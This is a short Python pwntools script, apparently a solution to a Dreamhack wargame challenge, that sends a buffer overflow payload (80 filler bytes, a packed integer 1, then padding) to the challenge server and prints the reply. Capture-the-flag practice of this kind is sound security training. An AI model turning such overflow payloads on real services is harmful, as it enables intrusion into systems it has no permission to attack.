from pwn import *

p = remote("host8.dreamhack.games", 18641)

payload = b"A" * 80        
payload += p32(1)          
payload += b"B" * (0x80 - len(payload))

p.send(payload)

print(p.recvall(timeout=2).decode(errors="ignore"))